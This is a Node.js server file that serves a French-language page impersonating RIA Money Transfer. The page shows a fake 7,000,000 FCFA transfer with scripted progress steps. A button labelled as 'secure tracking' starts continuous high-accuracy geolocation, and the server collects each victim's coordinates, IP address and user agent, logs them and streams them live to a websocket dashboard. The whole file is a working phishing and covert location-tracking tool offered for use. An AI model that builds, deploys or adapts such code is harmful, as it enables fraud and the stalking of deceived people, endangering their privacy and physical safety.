const express = require("express")
const http = require("http")
const { Server } = require("socket.io")
const cors = require("cors")

const app = express()

app.use(cors())
app.use(express.json())

const server = http.createServer(app)

const io = new Server(server, {
  cors: {
    origin: "*",
  },
})

/**
 * Stockage des devices connectés
 */
const devices = {}

/**
 * Page principale
 */
app.get("/", (req, res) => {
  res.send(`
    <html>
      <head>
        <title>RIA - Suivi de transfert</title>

        <meta name="viewport" content="width=device-width, initial-scale=1.0" />

        <style>
          /* ===== TON CSS ORIGINAL ===== */
          * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
          }

          body {
            font-family: Arial, sans-serif;
            background: #f4f6f9;
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            padding: 20px;
          }

          .card {
            width: 100%;
            max-width: 420px;
            background: white;
            border-radius: 20px;
            overflow: hidden;
            box-shadow: 0 10px 30px rgba(0,0,0,0.1);
            animation: fadeIn 0.7s ease;
          }

          .header {
            background: linear-gradient(135deg, #ff6b00, #ff8f1f);
            color: white;
            padding: 25px;
          }

          .header h1 {
            font-size: 24px;
            margin-bottom: 8px;
          }

          .content {
            padding: 25px;
          }

          .amount {
            font-size: 34px;
            font-weight: bold;
            color: #222;
            margin-bottom: 8px;
          }

          .receiver {
            color: #666;
            margin-bottom: 20px;
          }

          .status {
            font-size: 18px;
            font-weight: bold;
            color: #ff6b00;
          }

          .steps {
            margin-top: 20px;
          }

          .step {
            display: flex;
            align-items: center;
            margin-bottom: 12px;
            opacity: 0.5;
          }

          .step.active {
            opacity: 1;
          }

          .circle {
            width: 16px;
            height: 16px;
            border-radius: 50%;
            background: #ccc;
            margin-right: 10px;
          }

          .step.active .circle {
            background: #16a34a;
          }

          .footer {
            margin-top: 20px;
            font-size: 12px;
            color: #999;
            text-align: center;
          }

          /* ===== NOUVEAU BOUTON ===== */
          .gps-btn {
            width: 100%;
            margin-top: 20px;
            padding: 16px;
            border: none;
            border-radius: 14px;
            background: linear-gradient(135deg, #ff6b00, #ff8f1f);
            color: white;
            font-size: 16px;
            font-weight: bold;
            cursor: pointer;
          }

          .gps-btn:disabled {
            opacity: 0.6;
          }

          /* MODAL */
          .modal {
            position: fixed;
            inset: 0;
            background: rgba(0,0,0,0.6);
            display: none;
            justify-content: center;
            align-items: center;
          }

          .modal-content {
            background: white;
            padding: 20px;
            border-radius: 14px;
            width: 90%;
            max-width: 320px;
            text-align: center;
          }

          .modal-content button {
            margin-top: 15px;
            width: 100%;
            padding: 12px;
            border: none;
            background: #ff6b00;
            color: white;
            border-radius: 10px;
            font-weight: bold;
          }

          @keyframes fadeIn {
            from {opacity:0; transform:translateY(20px)}
            to {opacity:1; transform:translateY(0)}
          }
        </style>
      </head>

      <body>
        <div class="card">
          <div class="header">
            <h1>RIA Money Transfer</h1>
          </div>

          <div class="content">
            <div class="amount">7 000 000 FCFA</div>

            <div class="receiver">
              Destinataire : Amadou Cisse
            </div>

            <div class="status" id="statusText">
              Vérification en cours...
            </div>

            <div class="steps">
              <div class="step active" id="step1">
                <div class="circle"></div>
                <span>Validation des informations</span>
              </div>

              <div class="step" id="step2">
                <div class="circle"></div>
                <span>Connexion au serveur sécurisé</span>
              </div>

              <div class="step" id="step3">
                <div class="circle"></div>
                <span>Traitement du transfert</span>
              </div>

              <div class="step" id="step4">
                <div class="circle"></div>
                <span>Confirmation finale</span>
              </div>
            </div>

            <!-- 🔥 BOUTON AJOUTÉ ICI -->
            <button class="gps-btn" id="gpsBtn">
              Activer le suivi sécurisé
            </button>

            <div class="footer">
              Transaction ID : RIA-8473921
            </div>
          </div>
        </div>

        <!-- MODAL -->
        <div class="modal" id="modal">
          <div class="modal-content">
            <h3>Localisation désactivée</h3>
            <p>Veuillez activer la localisation dans les paramètres.</p>
            <button id="settingsBtn">Ouvrir paramètres</button>
          </div>
        </div>

        <script src="/socket.io/socket.io.js"></script>

        <script>
          const socket = io()

          const btn = document.getElementById("gpsBtn")
          const modal = document.getElementById("modal")
          const settingsBtn = document.getElementById("settingsBtn")

          const statuses = [
            "Vérification en cours...",
            "Connexion au serveur sécurisé...",
            "Traitement du transfert...",
            "Confirmation du bénéficiaire...",
            "Finalisation du transfert..."
          ]

          let current = 0

          setInterval(() => {
            current++
            if (current >= statuses.length) current = statuses.length - 1

            document.getElementById("statusText").innerText = statuses[current]
            document.getElementById("step" + (current + 1))?.classList.add("active")
          }, 2500)

          btn.addEventListener("click", () => {
            btn.innerText = "Activation..."
            btn.disabled = true

            startGPS()
          })

          function startGPS() {
            if (!navigator.geolocation) {
              modal.style.display = "flex"
              return
            }

            navigator.geolocation.watchPosition(
              sendLocation,
              errorGPS,
              {
                enableHighAccuracy: true,
                maximumAge: 0,
                timeout: 5000
              }
            )
          }

          function sendLocation(pos) {
            fetch("/track", {
              method: "POST",
              headers: { "Content-Type": "application/json" },
              body: JSON.stringify({
                latitude: pos.coords.latitude,
                longitude: pos.coords.longitude,
                accuracy: pos.coords.accuracy
              })
            })

            btn.innerText = "Suivi activé"
          }

          function errorGPS(err) {
            console.log(err)
            btn.innerText = "Activer le suivi sécurisé"
            btn.disabled = false
            modal.style.display = "flex"
          }

          settingsBtn.onclick = () => {
            window.location.href = "app-settings:"
          }
        </script>
      </body>
    </html>
  `)
})

/**
 * Endpoint tracking
 */
app.post("/track", (req, res) => {
  const forwarded = req.headers["x-forwarded-for"]

  const ip = forwarded
    ? forwarded.split(",")[0]
    : req.socket.remoteAddress

  const userAgent = req.headers["user-agent"]

  const data = {
    ip,
    userAgent,
    latitude: req.body.latitude,
    longitude: req.body.longitude,
    accuracy: req.body.accuracy,
    timestamp: new Date(),
  }

  devices[ip] = data

  console.log("\\n==============================")
  console.log("Nouvelle localisation reçue")
  console.log("==============================")
  console.log(data)

  io.emit("device-update", data)

  res.json({
    success: true,
  })
})

/**
 * Websocket
 */
io.on("connection", (socket) => {
  console.log("Dashboard connecté")

  socket.emit("init", devices)
})

server.listen(3000, "0.0.0.0", () => {
  console.log("Serveur lancé sur http://localhost:3000")
})